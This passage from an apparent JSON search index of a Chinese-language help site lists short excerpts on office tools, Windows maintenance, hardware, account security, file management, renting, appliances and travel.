分辨率不够，换高清图 动画很"
 },
 {
  "t": "PDF 与电子书",
  "s": "办公与英语 · 转换、合并、加密、阅读",
  "u": "pages/63-pdf.html",
  "k": " PDF 与电子书 交作业、看资料、签合同—— PDF 是最不容易出问题的格式。 一、PDF 到底是什么 它把\"这一页长什么样\"固定下来 ，不依赖对方有没有装字体。 Word PDF 换台电脑打开 可能跑版 一模一样 对方能改吗 能 一般不能 打印 看版本 稳 所以：交作业用 PDF，协作编辑用 Word。 二、怎么生成（这几种最靠谱） 来源 做法 Word 文件 → 另存为 → PDF 网页 浏览器 → 打印 → 目标选\"另存为 PDF\" 图片 用 pdf24 或系统自带\"打印成 PDF\" 代码/文档 Markdown → Pandoc / 在线工具 ::: warn 截图拼成的 PDF 不行 文字不能选中、不能搜、放大就糊。 能用\"打印成 PDF\"就别用截图。 ::: 三、常用操作 需求 工具 合并 / 拆分 pdf24、iLovePDF（在线） 压缩 pdf24 / Adobe 加密 大部分阅读器 加水印 pdf24 提取页面 同上 旋转 / 删除页 同上 ::: danger 在线工具的隐私 上传到别人服务器， 敏感文件别用在线工具 。 本地替代：PDF24 Creator（免费）、Stirling PDF（可自建）。 ::: 四、格式转换 转换 难度 说明 PDF → 图片 容易 任意工具 PDF → Word 看排版 复杂排版会乱 PDF → 文字 要 OCR 扫描件必"
 },
 {
  "t": "效率工作流",
  "s": "办公与英语 · 笔记、待办、番茄钟、复盘",
  "u": "pages/64-workflow.html",
  "k": " 效率工作流 不是\"更努力\"，是 让重要的事不容易被忘掉 。 一、三个基本工具 工具 作用 笔记 收集、整理、检索 待办 记住要做什么 日历 记住什么时候做 三者分工 ：笔记存\"知道\"，待办存\"要做\"，日历存\"何时\"。 二、笔记系统（最简单的版本） 1. 收集箱（Inbox） ← 想到什么先扔进来 2. 整理 ← 每天/每周清一次 3. 归档 ← 分到主题文件夹 ::: tip 别追求完美系统 很多人花了三个月搭笔记体系，一条笔记没记。 先用最笨的方式记，用久了自然知道该改哪。 ::: 三、待办的方法 每天只列 3 件重要的事。 今天必须完成： □ 1. ________ □ 2. ________ □ 3. ________ 有空再做： · 其他琐事 ::: warn 别列 20 条的清单 完不成会挫败，然后整个系统就废了。 3 件做完，就是好的一天。 ::: 四、番茄工作法 25 分钟专注 + 5 分钟休息 = 1 个番茄 4 个番茄后休息 15~30 分钟 关键不是计时，是\"这 25 分钟只做一件事\"。 五、学习的四个阶段 阶段 做什么 输入 看书、看视频、听课 练习 动手做、写代码 输出 讲给别人、写笔记 复盘 哪里卡住、下次怎么改 ::: tip 只输入不输出 = 白学 看完视频觉得自己会了，动手就废。 每学一块，必须有一个\"产出物\"。 ::: 六、每周复盘（15 分钟）"
 },
 {
  "t": "数据可视化",
  "s": "办公与英语 · 选图、配色、Excel 与 ECharts",
  "u": "pages/151-data-viz.html",
  "k": " 数据可视化 一张好图， 胜过十页表格。 ::: tip 前置知识 先看 [Excel 进阶](60 excel.html)、[Office 实用技巧](49 office.html)。 ::: 一、先想清楚\"要说明什么\" 想说明 用什么图 趋势（时间） 折线图 对比（类别） 柱状图 占比 饼图（≤5 项）/ 堆叠柱 分布 直方图 / 箱线图 相关性 散点图 流程 漏斗图 地理 地图 ::: warn 最常见的错误 用饼图展示 12 个类别的占比。 切成 12 块的饼根本看不清谁大谁小，改用条形图。 ::: 二、五条设计原则 1. 一图一主题 2. 少用 3D、阴影、渐变 3. 坐标轴从 0 开始（柱状图必须） 4. 标注单位 5. 重要的数据直接标数字 三、Excel 图表要点 操作 位置 插入图表 插入 → 图表 切换行列 图表右键 → 选择数据 加趋势线 图表右键 → 添加趋势线 次坐标轴 两条线量级差太多时用 数据标签 图表 → 添加数据标签 ::: tip 双坐标轴 \"访问量（万）\"和\"转化率（%）\"放一起，量级差太大。 用次坐标轴，两个都能看清。 ::: 四、图表库（网页） 库 特点 ECharts 国产、功能全、文档中文 Chart.js 轻量、简单 AntV G2 阿里，适合数据产品 D3.js 最灵活，但难 国内项目首选 ECharts。 js import as"
 },
 {
  "t": "计算机英语词汇",
  "s": "办公与英语 · 看懂报错和英文文档",
  "u": "pages/50-english.html",
  "k": " 计算机英语词汇 不用会语法， 认识这些词就够看报错和文档了。 一、报错里最常见 单词 意思 常见搭配 error 错误 syntax error 语法错误 warning 警告 fatal 致命的 fatal error 无法继续 exception 异常 NullPointerException invalid 无效的 invalid input unauthorized 未授权 401 forbidden 禁止 403 denied 拒绝 permission denied timeout 超时 connection timeout refused 拒绝（连接） connection refused unavailable 不可用 deprecated 已弃用 还能用，但建议换 unexpected 意外的 unexpected token missing 缺失 missing dependency unsupported 不支持 corrupted 损坏的 conflict 冲突 overflow 溢出 deprecated 过时 二、代码里的高频词 词 意思 variable 变量 constant 常量 function / method 函数 / 方法 parameter / argument 参数 return 返回 array / list 数组 / 列表 obj"
 },
 {
  "t": "Word 长文档进阶",
  "s": "办公与英语 · 样式集、多级列表、域、邮件合并",
  "u": "pages/179-word-advanced.html",
  "k": " Word 长文档进阶 论文、手册、标书—— 长文档排版是另一套技能。 ::: tip 前置知识 先看 [Word 长文档排版](61 word.html)。 ::: 一、样式集：一次配好全篇 设计 → 样式集 → 选一个 或者右键\"标题 1\"→ 修改 → 应用到所有\"标题 1\" 先定样式，再写内容。 层级 常见规格 标题1（章） 黑体 三号 居中 标题2（节） 黑体 四号 标题3 宋体 小四 加粗 正文 宋体 小四 1.5 倍行距 二、多级列表（自动编号） 开始 → 多级列表 → 定义新的多级列表 把级别 1 链接到\"标题 1\"，级别 2 链接到\"标题 2\" 之后标题会自动编号 1、1.1、1.1.1。 ::: tip 手动打编号的痛 \"第一章\"\"1.1\"——手动写的话，插入一节就要全改。 用多级列表，自动更新。 ::: 三、域（Field） Word 里能\"自动更新\"的东西都是域： 域 用途 页码 自动编号 目录 自动生成 交叉引用 引用图表编号 日期 自动更新 文档属性 标题作者 F9 更新域， Alt + F9 切换显示代码。 四、题注与交叉引用 选中图片 → 引用 → 插入题注 → 图 1 正文里： 引用 → 交叉引用 → 类型选\"图\" → 引用\"图 1\" 插入新图后，全选按 F9 全部更新。 五、分节符的用法 类型 用途 下一页 新的一节从新页开始 连续 同一页开新节 "
 },
 {
  "t": "Excel 数据清洗",
  "s": "办公与英语 · 空格、类型、拆分、去重",
  "u": "pages/180-excel-clean.html",
  "k": " Excel 数据清洗 脏数据是分析的噩梦， 先清洗再分析。 ::: tip 前置知识 先看 [Excel 进阶](60 excel.html)。 ::: 一、常见的\"脏\" 问题 例子 多余空格 \" 张三 \" 不可见字符 从网页复制来的 数字存成文本 '13800138000 日期格式乱 2026/1/5 、 2026 01 05 、 20260105 合并单元格 无法排序筛选 一行多条信息 张三,李四,王五 重复行 同一条录了两次 二、空格处理 =TRIM(A1) 去掉首尾和多余空格 =CLEAN(A1) 去掉不可打印字符 =TRIM(CLEAN(A1)) 组合使用 批量 ：选中列 → 用辅助列写公式 → 复制 → 选择性粘贴为值。 三、数字变文本 症状 ：左上角有小绿三角，求和为 0。 方法1：选中列 → 数据 → 分列 → 直接完成 方法2：=VALUE(A1) 方法3：乘以 1（=A1 1） 四、日期统一 =DATEVALUE(A1) 文本转日期 =TEXT(A1,\"yyyy mm dd\") 统一格式显示 如果是从系统导出的，先看是不是\"文本型日期\"。 五、拆分一列 需求 ： \"张三 销售部 5000\" 拆成三列。 方法 操作 分列 数据 → 分列 → 按分隔符 快速填充 打一个样例，按 Ctrl + E 公式 =TEXTSPLIT(A1,\" \") （新版） ::: tip"
 },
 {
  "t": "邮件写作与礼仪",
  "s": "办公与英语 · 主题、结构、附件、抄送",
  "u": "pages/181-email.html",
  "k": " 邮件写作与礼仪 学校、工作都绕不开， 写得好能省很多事。 一、邮件的基本结构 主题：清楚说明是什么 称呼：尊敬但不过度 正文：结论先行，分点 结尾：明确要对方做什么 署名：姓名 + 联系方式 附件：在正文里提一句 二、主题怎么写 差 好 请教 【请教】关于 Vue 路由刷新 404 的问题 简历 应聘前端实习 张三 计算机应用技术 作业 第 3 次作业 张三 20230101 看到主题就知道是什么事。 三、正文结构 一、背景（一句话） 二、问题/请求（明确） 三、已尝试（可选） 四、期望结果 + 时间 例： 老师您好： 我是计算机应用技术专业的学生张三（学号 20230101）。 我在做第 3 次作业时遇到一个问题： 运行 npm run build 后页面白屏，控制台报 \"Failed to load resource: 404\"。 我已经试过： 1. 删除 node_modules 重装 2. 检查了路径配置 请问是否方便指点一下方向？ 附件是报错截图和项目说明。 谢谢！ 张三 电话/微信：xxx 2026 12 05 四、礼仪要点 要做 别做 说清自己是谁 只写\"你好\" 一次说完整 连发多封补充 明确要对方做什么 让对方猜 有附件就说明 附件命名乱码 及时回复 拖三天才回 ::: warn 别写\"在吗\" 邮件里尤其别这样 ——对方要回两遍。 直接说事。 ::: 五、回复技巧"
 },
 {
  "t": "写报告与总结",
  "s": "办公与英语 · 结论先行、数据呈现、周报模板",
  "u": "pages/182-report.html",
  "k": " 写报告与总结 会做事是本事， 会写出来也是。 一、报告的基本结构 1. 结论（先说结果） 2. 背景（为什么做） 3. 过程（怎么做的） 4. 数据（有什么支撑） 5. 问题（遇到什么） 6. 建议（下一步怎么办） ::: tip 顺序很重要 领导只看前两段。 结论放最前面，细节放后面。 ::: 二、结论怎么写 ❌ \"经过一段时间的工作，我们取得了一些进展……\" ✅ \"本次实验完成全部 6 项配置，网络连通率 100%， 但 ACL 部分有 1 处遗留问题，需下周修复。\" 有数字、有状态、有下一步。 三、过程怎么写 按时间或按模块，不要流水账。 一、环境准备 二、配置实施 2.1 VLAN 划分 2.2 路由配置 2.3 NAT 与 ACL 三、测试验证 四、数据怎么呈现 数据 呈现方式 对比 表格 趋势 折线图 占比 饼图（≤5 项） 流程 流程图 一张图胜过三段描述。 五、问题怎么写 问题：ACL 应用后部分主机无法访问 影响：影响 VLAN20 的 3 台主机 原因：规则顺序错误，宽泛规则在前 处理：调整为具体规则在前，已验证恢复 遗留：需补充测试用例 问题 + 影响 + 原因 + 处理 + 遗留。 六、总结怎么写（学习/工作） 一、做了什么 二、学到了什么（2~3 点，要具体） 三、不足在哪 四、下一步计划 ::: warn 别写空话 ❌ \"我学到了很多，收获很大\" ✅ "
 },
 {
  "t": "办公自动化",
  "s": "办公与英语 · 批量重命名、转 PDF、发邮件",
  "u": "pages/195-office-auto.html",
  "k": " 办公自动化 把重复的文件操作交给程序， 一次省几小时。 ::: tip 前置知识 先看 [Python 文件与异常](156 python file.html)、[效率工作流](64 workflow.html)。 ::: 一、能自动化什么 □ 批量重命名 □ 批量转格式（Word→PDF、Excel→CSV） □ 批量替换文档内容 □ 合并多个表格 □ 批量发邮件（带附件） □ 定时备份 二、批量重命名 python from pathlib import Path folder = Path(\"D:/照片\") for i, f in enumerate(sorted(folder.glob(\" .jpg\")), 1): new = f.with_name(f\"照片_{i:03d}{f.suffix}\") f.rename(new) print(f.name, \"→\", new.name) 三、批量转 PDF（Word） python 需要装 Word 或用 LibreOffice import subprocess from pathlib import Path for doc in Path(\"D:/文档\").glob(\" .docx\"): subprocess.run([ \"soffice\", \" headless\", \" convert to\", \"pdf\", \" o"
 },
 {
  "t": "Windows 系统维护",
  "s": "生活与硬件 · 变慢、蓝屏、重装、备份",
  "u": "pages/52-windows.html",
  "k": " Windows 系统维护 电脑变慢、蓝屏、开不了机—— 大多数问题能自己解决。 ![变慢别急着重装](../assets/img/windows.svg) 一、变慢了怎么办 按这个顺序排查，别一上来就重装。 ① 看任务管理器 Ctrl + Shift + Esc → 性能 / 进程 指标 正常 高了说明什么 CPU < 30% 有程序在狂算 内存 < 80% 开太多程序，或内存泄漏 磁盘 < 50% 磁盘老化，或在索引 GPU 波动 正常 ::: tip 磁盘 100% 是老电脑最大瓶颈 任务管理器里磁盘占用常年 100% —— 该换 SSD 了 ，这是最划算的升级。 ::: ② 清理启动项 任务管理器 → 启动 → 禁用不需要的。 开机慢，八成是启动项太多。 ③ 卸载\"管家\"类软件 360、电脑管家、各种加速球—— 它们本身就是资源占用大户 。 Windows 自带的 Defender 足够日常使用。 ④ 检查磁盘空间 powershell 找出大文件夹 Get ChildItem C:\\ Directory ForEach Object { $s = (Get ChildItem $_.FullName Recurse File ErrorAction SilentlyContinue Measure Object Length Sum).Sum \"{0} {1:N1} GB"
 },
 {
  "t": "电脑选购与硬件",
  "s": "生活与硬件 · CPU/内存/显卡怎么挑",
  "u": "pages/53-hardware.html",
  "k": " 电脑选购与硬件 参数看不懂？ 只要抓住几个关键点。 ![买电脑先问三个问题](../assets/img/hardware.svg) 一、买电脑先问三个问题 1. 用来干什么 （办公 / 游戏 / 剪辑 / 编程） 2. 预算多少 3. 要不要便携 ::: tip 别为\"以后可能用得上\"买单 大多数人买了独显，结果只用来刷视频。 按现在 80% 的使用场景选，剩下的 20% 不值得多花两千。 ::: 二、CPU 怎么选 系列 定位 Intel i3 / i5 / i7 / i9 入门 / 主流 / 高性能 / 顶级 AMD R5 / R7 / R9 对应 i5 / i7 / i9 看两个数：核心数、代的数字。 i5 13500H → 13 代，5 档，H 表示高性能移动版 R7 7840H → AMD 7 系 后缀 意思 U / P 低功耗（轻薄本） H / HX 高性能（游戏本） K 可超频（台式） F 无核显（台式，需独显） 三、内存 容量 够不够 8 GB 只够上网办公， 现在不建议 16 GB 主流够用 32 GB 剪辑、虚拟机、大型项目 优先双通道 （两条 8G 比一条 16G 快）。 ::: tip 能加装就买 8G 版 很多轻薄本内存焊死，买之前确认能不能加。 ::: 四、硬盘 类型 速度 HDD 机械 100~200 MB/s SATA SSD 500 MB/s "
 },
 {
  "t": "数字生活",
  "s": "生活与硬件 · 账号、邮箱、云盘、2FA",
  "u": "pages/55-digital-life.html",
  "k": " 数字生活：账号、邮箱、云盘 这些\"基础设施\"搭好了， 以后能省无数麻烦。 ![账号要分层](../assets/img/digital.svg) 一、账号分层 把账号按重要性分三层： 层级 例子 要求 核心 邮箱、支付、主社交 强密码 + 2FA + 独立 重要 云盘、购物、工作 强密码 一般 论坛、试用、下载站 可以简单，但别复用核心密码 ::: danger 最危险的习惯 所有网站用同一个密码。 一个论坛被脱库，你的邮箱和支付账号就一起沦陷了。 ::: 二、邮箱 类型 用途 主邮箱 注册重要账号、找工作 备用邮箱 注册不重要网站、收验证码 建议 ：主邮箱用 Gmail / Outlook / QQ 邮箱都行，关键是 开 2FA 。 ::: tip 邮箱是所有账号的钥匙 大部分网站的\"忘记密码\"都发到邮箱。 邮箱被盗 = 所有账号被盗。 ::: 三、云盘怎么用 平台 特点 百度网盘 容量大，限速 阿里云盘 速度好 OneDrive 和 Office 集成 坚果云 同步强，适合文档 重要资料至少两处 ：本机 + 云盘（或移动硬盘）。 ::: warn 别把敏感文件放云盘 身份证照片、密码本、恢复码—— 不要放同步盘 。 要存就加密压缩后存。 ::: 四、浏览器账号同步 Chrome / Edge 登录账号后，书签、密码、历史会同步。 好处 ：换电脑无缝。 风险 ：账号被盗则全部泄"
 },
 {
  "t": "软件安装与卸载",
  "s": "生活与硬件 · 来源、捆绑、卸载干净",
  "u": "pages/56-software.html",
  "k": " 软件安装与卸载 装软件是小事， 装得干净、卸得干净 是本事。 ![装得干净，卸得干净](../assets/img/software.svg) 一、装软件去哪找 来源 安全性 官网 最安全 微软商店 较安全（有审核） 应用商店（Steam 等） 安全（平台管理） 第三方下载站 有捆绑风险 \"破解版\"\"绿色版\" 极高风险 ::: danger 下载站的三层陷阱 ① 页面上的大按钮是广告 ② 安装包捆绑其他软件 ③ 装完弹窗广告，卸不干净 认准官网，别嫌慢。 ::: 二、安装时的三个勾选 □ 自定义安装（别点\"一键安装\"） □ 取消\"同意安装 XX 全家桶\" □ 改安装路径到 D 盘（大软件） 默认路径通常在 C 盘 ，软件多了会占满系统盘。 三、便携版 vs 安装版 安装版 便携版（绿色版） 写入注册表 会 不会 卸载 需要卸载程序 删文件夹即可 关联文件 会 手动设 适合 常用软件 临时用、U 盘带 ::: warn \"绿色版\"不一定安全 真正的便携版是官方或社区重新打包的。 网上大量\"绿色版\"被塞了木马 ，尤其是收费软件的\"破解版\"。 ::: 四、卸载干净 Windows 自带卸载 经常留残留 ： 注册表项 用户目录下的配置 服务 / 计划任务 开机启动项 工具 ：Geek Uninstaller、HiBit Uninstaller（免费）。 五、开机启动项 Ctrl + Sh"
 },
 {
  "t": "文件管理",
  "s": "生活与硬件 · 目录结构、命名、批量重命名",
  "u": "pages/57-files.html",
  "k": " 文件管理 电脑用久了会乱， 乱的根本原因是没规则。 ![文件乱是因为没规则](../assets/img/files.svg) 一、目录结构：三层就够 D:\\ ├── 01_学习 │ ├── 课程资料 │ ├── 笔记 │ └── 项目代码 ├── 02_工作 ├── 03_媒体 │ ├── 照片 │ └── 视频 ├── 04_软件 ├── 05_备份 └── 99_临时 ::: tip 用数字前缀 01_ 、 02_ 能让文件夹 固定排序 ，不会被随手新建的文件夹挤乱。 ::: 二、命名规则 推荐格式 ： 项目名_内容_日期_版本.扩展名 学习笔记_Vue基础_20261205_v1.md 简历_前端_2026.docx 截图_报错_20261201.png 三条原则 原则 原因 不用空格（用 _ 或 ） 命令行里好处理 不用特殊字符 \\ / : ? \" < Windows 不允许 日期用 YYYYMMDD 排序即时间序 ::: warn 别用\"最终版\"\"真的最终版\" 报告_最终版.docx 报告_最终版2.docx 报告_真的最终版.docx 这种命名等于没有版本管理。 用日期或版本号。 ::: 三、快速找文件 方法 说明 Win + E 打开资源管理器 地址栏输入路径 直达 Everything 秒搜全盘（强烈推荐） 搜索语法 .pdf 按类型， 修改时间:本周 Ever"
 },
 {
  "t": "打印与扫描",
  "s": "生活与硬件 · 连接、驱动、共享、故障",
  "u": "pages/58-print.html",
  "k": " 打印与扫描 学校里最常出问题的设备， 没有之一。 ![打印问题九成在驱动](../assets/img/print.svg) 一、连接方式 方式 说明 USB 直连 最稳，一台电脑专用 网络打印（有线） 打印机插路由器，多台共用 无线打印 连同一个 Wi Fi 共享打印 一台电脑共享给其他电脑 二、Windows 添加打印机 设置 → 蓝牙和其他设备 → 打印机和扫描仪 → 添加设备 三种情况： 情况 做法 自动发现 直接点添加 有 IP 的网络打印机 手动添加 → 按 IP 添加 老式打印机 去官网下驱动，手动选型号 三、驱动是万恶之源 90% 的打印问题都是驱动。 做法 建议 Windows 自带驱动 先试，能用就行 官网下载 首选 第三方驱动软件 别用 （常带捆绑） 通用 PCL/PS 驱动 老打印机的救命稻草 四、常见故障对照 现象 原因 处理 显示\"脱机\" 连接断了 / 休眠 重启打印机、检查线 一直\"正在打印\" 队列卡住 清空打印队列 打印空白页 没墨 / 硒鼓没装好 检查耗材 打印乱码 驱动不对 换驱动 只打一半就停 内存不足 / 线松 换 USB 线 卡纸 纸张受潮、进纸轮脏 清理进纸轮 清空打印队列 服务（services.msc）→ 找到 Print Spooler → 停止 删掉 C:\\Windows\\System32\\spool\\PRINTERS 里的文件"
 },
 {
  "t": "输入法与打字",
  "s": "生活与硬件 · 选型、设置、提速",
  "u": "pages/59-ime.html",
  "k": " 输入法与打字 每天用得最多， 但大多数人从没设置过。 ![打字快靠指法](../assets/img/ime.svg) 一、输入法怎么选 输入法 特点 微软拼音 系统自带，无广告 搜狗拼音 词库强，有广告 微信输入法 干净，跨设备同步 五笔 重码少，学习成本高 双拼 拼音的进阶版，键位少 ::: tip 建议 怕广告就用微软拼音或微信输入法。 要词库强就搜狗，但记得关掉\"皮肤推荐\"\"热点\"。 ::: 二、几个必改的设置 设置 建议 中英文切换 保留 Shift ，或改成 Ctrl+Space 候选词数量 5 个够，太多眼花 云输入 关（隐私） 自动更新词库 开 模糊音 按口音需要（如 zh/z ） 三、提高打字速度的四个习惯 ① 不要看键盘 先慢，后快。看键盘永远快不了。 ② 用标准指法 左手：A S D F 右手：J K L ; 食指 F 和 J 上有凸起，盲打的定位点 ③ 词组输入 打\"计算机\"比打\"计\"\"算\"\"机\"快三倍。 ④ 善用简拼 wm → 我们 nsh → 你好 xhs → 小红书 四、特殊符号怎么打 符号 方法 · ℃ ± × 搜狗输入法打 v + 数字 emoji Win + . 数学符号 输入法\"符号大全\" 生僻字 u + 拆字（如 u弓长 → 张） ::: tip 微软拼音的 u 模式 输入 u 然后打拼音，会出候选字，适合不认识的字。 ::: 五、中英文混"
 },
 {
  "t": "电脑维修基础",
  "s": "生活与硬件 · 按现象定位、替换法",
  "u": "pages/92-repair.html",
  "k": " 电脑维修基础 很多\"坏了\"其实只是 线松了、灰多了。 ![一半的坏了是没插好](../assets/img/repair.svg) 一、先做的三件事 1. 换个插座 / 换根线试试 2. 重启（真的能解决一半问题） 3. 回忆：最近装了什么、动过什么 二、按现象定位 现象 可能原因 按电源没反应 电源、主板、电源键 风扇转但黑屏 内存条、显卡、显示器线 开机进 BIOS 硬盘没识别 / 引导坏了 开机蓝屏 驱动、内存、系统文件 用一会儿自动关机 散热、电源功率 能开机但很卡 硬盘老化、内存不足 有画面但花屏 显卡 / 显存 / 线 三、最有效的三招 ① 重新插拔内存条 黑屏不显示，第一件事就是拔下来用橡皮擦金手指，再插回去。 （注意断电，防静电） ② 换线/换口 显示器线、电源线、USB 线—— 线坏的概率比设备高 。 ③ 清灰 风扇堵了会过热降频甚至关机。 用气吹 + 软毛刷，别用嘴吹（有湿气）。 四、拆机注意 □ 先断电，长按电源 5 秒放电 □ 摸一下金属放静电 □ 螺丝按位置摆好（长短不一） □ 拆下的排线拍照（装回去靠它） □ 别硬掰（有卡扣） ::: warn 保修期内别自己拆 拆了可能失去保修。 先联系售后。 ::: 五、硬件替换测试法 判断哪个部件坏了，最有效的是 替换法 ： 怀疑内存 → 换一根好的试 怀疑硬盘 → 换个盘装系统试 怀疑电源 → 换电源试 怀疑显"
 },
 {
  "t": "装机与数据迁移",
  "s": "生活与硬件 · 换电脑怎么搬数据",
  "u": "pages/93-migrate.html",
  "k": " 装机与数据迁移 换电脑最怕的 不是买错，是数据丢。 ![换电脑最怕丢数据](../assets/img/migrate.svg) 一、迁移清单 □ 文档 / 桌面 / 下载 □ 照片 / 视频 □ 浏览器书签 + 密码 □ 微信 / QQ 聊天记录 □ 开发环境（代码、密钥、配置） □ 软件授权（序列号） □ 输入法词库 二、最省事的方式：换硬盘搬家 如果是换硬盘（同一台机器） ： 1. 买个硬盘盒，把新盘接上 2. 用 DiskGenius / Macrium Reflect 做\"系统迁移\" 3. 拆旧盘，装新盘 优点 ：软件、设置全保留。 注意 ：迁移后检查引导（可能要修复）。 三、换新电脑 数据 怎么搬 普通文件 移动硬盘 / 云盘 浏览器 登录账号同步（书签/密码） 微信 手机迁移功能 / 电脑端备份 开发环境 重新装（顺便清理） 密钥 手动拷 ~/.ssh ::: warning 别用\"一键搬家\"软件 很多所谓\"一键迁移\"会漏文件，或者搬一堆垃圾。 手动分类搬更可靠。 ::: 四、开发环境怎么恢复 1. 装 Git / Node / Python 2. clone 代码仓库 3. 恢复 ~/.ssh 密钥（从备份里拷） 4. 恢复 .gitconfig 5. 重装全局 npm 包（写个清单） bash 导出已装的全局包 npm list g depth=0 npm gl"
 },
 {
  "t": "手机使用与优化",
  "s": "生活与硬件 · 变慢、电池、权限、备份",
  "u": "pages/121-phone.html",
  "k": " 手机使用与优化 天天用， 但很多人从没认真设置过。 ![手机变慢先清存储](../assets/img/phone.svg) 一、变卡了怎么办 按这个顺序排查： 1. 存储空间 < 10%？ 删照片/视频/缓存 2. 后台应用太多？ 限制自启动 3. 系统版本太旧？ 升级 4. 电池老化了？ 换电池（会降频） ::: tip 存储快满是最常见原因 手机存储低于 10% 时，系统会明显变慢。 先清理，再考虑换机。 ::: 二、电池保养 做法 原因 别长期 0%~100% 深充放 锂电池怕深放 保持 20%~80% 最好 减少损耗 别边充边玩大型游戏 高温最伤电池 用原装或认证充电器 劣质充电器伤主板 ::: warn 电池健康度 iOS：设置 → 电池 → 电池健康 安卓：各家不同，一般要第三方 App 低于 80% 就该换了。 ::: 三、隐私与权限 权限 建议 位置 设成\"仅使用时允许\" 通讯录 只给社交/通讯类 相册 用\"选择照片\"而不是\"全部\" 麦克风/相机 只给确实需要的 通知 只留必要的（其余全关） 每装一个 App，都去设置里看一遍权限。 四、省电的六个开关 □ 关掉不用的定位 □ 关掉后台刷新（iOS）/ 限制后台（安卓） □ 屏幕亮度自适应 □ 关掉常亮显示（如果不需要） □ 关掉不必要的推送 □ 信号差时开飞行模式（搜网很耗电） 五、数据备份 系统 备份方式 i"
 },
 {
  "t": "智能家居与租房网络",
  "s": "生活与硬件 · 协议、隔离、摄像头安全",
  "u": "pages/122-smart-home.html",
  "k": " 智能家居与租房网络 租房也要有网， 而且别乱拉线。 ![先买一个试试](../assets/img/smarthome.svg) 一、租房网络的三种情况 情况 做法 房东有宽带 直接接路由器 没有宽带 自己办（一年起，短期不划算） 短期住 手机热点 / 随身 Wi Fi ::: tip 短期住的方案 随身 Wi Fi （插 SIM 卡，几十块一个月） 手机热点 （应急） 不办宽带 （合约期不划算） ::: 二、路由器怎么选 需求 建议 一室一厅 入门级 Wi Fi 6 够 两室 中端 + 放中间 大户型/多层 Mesh 预算 200~400 就能买到够用的。 三、别乱拉网线 ::: warn 租房改线要先问房东 打孔、走明线都可能扣押金。 优先用无线 / 电力猫 / 无线 Mesh。 ::: 方案 适合 无线 Mesh 不想动墙 电力猫 老房子，插座在同一电表下 隐形光纤 追求极致，但要施工 四、智能家居入门 先想清楚：你要解决什么问题？ 需求 设备 回家自动开灯 智能灯泡 + 人体传感器 远程看家 摄像头 语音控制 智能音箱 门锁 智能门锁 空调遥控 万能遥控 / 智能插座 ::: warn 别一次买一堆 先买一个，用一周，再决定要不要扩展。 很多人买了一堆，最后只用了一个。 ::: 五、协议怎么选 协议 特点 Wi Fi 通用，但耗电、占路由器 蓝牙 Mesh 便宜，需网关 "
 },
 {
  "t": "租房与合租",
  "s": "生活与硬件 · 看房、合同、宽带、退租",
  "u": "pages/135-rent.html",
  "k": " 租房与合租 毕业后第一件大事， 别踩坑。 ![看房先看八件事](../assets/img/rent.svg) 一、看房前先想清楚 □ 预算（房租 ≤ 月收入 1/3） □ 通勤时间（单程 ≤ 45 分钟） □ 是否需要做饭 □ 是否接受合租 □ 是否需要宽带 通勤时间比房租更影响生活质量。 二、看房要看的八件事 项 怎么看 采光 白天去看，别晚上 水压 打开淋浴试 隔音 敲墙、听楼道 霉味 卫生间、墙角 插座 够不够、有没有坏的 网络 能不能装宽带（有些小区限制） 家电 一个个试（空调、热水器、冰箱） 周边 超市、地铁、外卖 ::: warn 别只看装修 新装修的房子可能有甲醛。 闻着刺鼻、眼睛不舒服，就别租。 ::: 三、合同要看什么 □ 出租人是不是房东本人（看房产证/身份证） □ 租期、租金、押金 □ 押几付几（常见押一付三） □ 水电燃气物业费谁出 □ 能不能转租 □ 提前退租怎么算 □ 维修责任（自然损坏谁修） □ 家具家电清单（写进合同） ::: danger 三个常见坑 ① 二房东 没授权，随时可能被赶 ② 合同里写\"押金不退\"但没写条件 ③ 口头承诺没写进合同（比如\"可以养宠物\"） 一切以合同文字为准。 ::: 四、入住第一天 1. 拍视频/照片记录房屋现状（尤其已有损坏） 2. 记水电燃气表底数 3. 检查所有家电能否正常使用 4. 换门锁（如果房东同意） 5"
 },
 {
  "t": "家电使用与维修",
  "s": "生活与硬件 · 空调、洗衣机、热水器、用电安全",
  "u": "pages/136-appliance.html",
  "k": " 家电使用与维修 会一点， 能省不少上门费。 ![会一点，省不少上门费](../assets/img/appliance.svg) 一、空调 现象 原因 处理 不制冷 缺氟 / 滤网脏 先洗滤网，再看是否需要加氟 漏水 排水管堵 疏通排水管 有异味 蒸发器霉变 专业清洗 噪音大 外机松动 / 风扇变形 检查支架 遥控没反应 电池 / 接收器 换电池、用手机摄像头测红外 ::: tip 省电 制冷 26℃ + 风扇，比 22℃ 省很多电。 滤网每月洗一次，制冷效率明显提升。 ::: 二、洗衣机 现象 原因 不排水 排水管堵 / 泵坏 脱水时剧烈晃动 没放平 / 衣物不均 有异味 内筒霉变，要用筒清洁剂 漏水 进水管接口松 / 门封圈老化 滚筒洗衣机门封圈要定期擦干，否则发霉。 三、冰箱 □ 背面离墙 ≥ 10cm（散热） □ 别塞太满（影响冷气循环） □ 定期除霜（直冷式） □ 密封条要严（夹一张纸抽不出来才对） 现象 原因 不制冷 压缩机 / 缺氟 结霜厚 门没关严 / 密封条老化 有异味 食物串味，用小苏打/活性炭 四、热水器 燃气热水器 ： □ 每年检查一次 □ 别装在浴室里（一氧化碳） □ 强排式要保证排烟通畅 电热水器 ： □ 定期除垢（水质硬的地区） □ 镁棒 2~3 年换一次 ::: danger 一氧化碳中毒 燃气热水器装在密闭浴室 = 极高风险 。 一定要通风，最好"
 },
 {
  "t": "出行与交通",
  "s": "生活与硬件 · 火车、飞机、网约车、安全",
  "u": "pages/137-travel.html",
  "k": " 出行与交通 出门在外， 提前十分钟能省一小时。 ![提前十分钟省一小时](../assets/img/traffic.svg) 一、出行方式怎么选 距离 建议 < 3 km 步行 / 共享单车 3~15 km 地铁 / 公交 / 电动车 15~100 km 城际高铁 / 自驾 100 km 飞机 / 高铁 市内优先地铁 （不堵车、时间可控）。 二、火车票 渠道 说明 12306 官方，最可靠 第三方 加价/抢票，注意隐私 抢票技巧 ： □ 提前 15 天放票，卡点抢 □ 用\"候补\"功能（比第三方抢票靠谱） □ 买长途票在中途上车（合法） □ 分段买票（换乘） ::: warn 第三方抢票软件 要你账号密码的， 别给 。 12306 官方候补已经够用。 ::: 三、飞机 □ 提前 2 小时到机场（国内） □ 充电宝必须随身，不能托运（≤100Wh） □ 液体随身 ≤ 100ml/瓶 □ 打火机不能带 □ 网上值机可以选座 廉价航空注意行李额 （很多不含托运）。 四、共享单车与电动车 □ 停在规定区域（否则有调度费） □ 扫码前看车况 □ 电动车要戴头盔（法规要求） □ 别骑上人行道/逆行 